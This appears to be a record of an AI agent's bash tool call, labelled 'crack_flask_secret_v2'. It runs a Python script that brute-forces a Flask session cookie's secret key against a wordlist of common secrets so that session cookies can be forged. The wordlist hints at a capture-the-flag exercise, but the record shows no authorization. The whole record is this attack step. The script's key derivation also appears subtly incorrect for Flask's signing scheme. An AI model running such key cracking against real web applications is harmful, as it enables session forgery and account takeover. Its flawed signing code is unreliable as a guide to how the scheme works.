# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"python3 - \u003c\u003c'EOF'\nimport base64, hashlib, hmac\nval = b\"eyJ1c2VyX2lkIjoxMDAzMn0.aw0ZVg\"\nsig = \"OctH5hbJs3g-yrk0Ny-uwFZ8pXQ\"\ndef sign(key):\n    dk = hashlib.sha1(key.encode() + b'cookie-signature').digest()\n    return base64.urlsafe_b64encode(hmac.new(dk, val, hashlib.sha1).digest()).rstrip(b'=').decode()\nkeys = [\"secret\",\"secret_key\",\"supersecret\",\"flag\",\"dev\",\"test\",\"password\",\"trading\",\"tradingplatform\",\"key\",\"changeme\",\"s3cr3t\",\"secretkey\",\"session\",\"admin\",\"123456\",\"qwerty\",\"letmein\",\"default\",\"flask\",\"app\",\"my-secret-key\",\"this-is-a-secret\",\"ctf\",\"CTF\",\"keyboard cat\",\"you-will-never-guess\",\"super-secret-key\",\"hard to guess string\"]\nfor k in keys:\n    if sign(k) == sig:\n        print(\"FOUND\", repr(k)); break\nelse:\n    print(\"not found\")\nEOF"},"identifier":"crack_flask_secret_v2"}
```

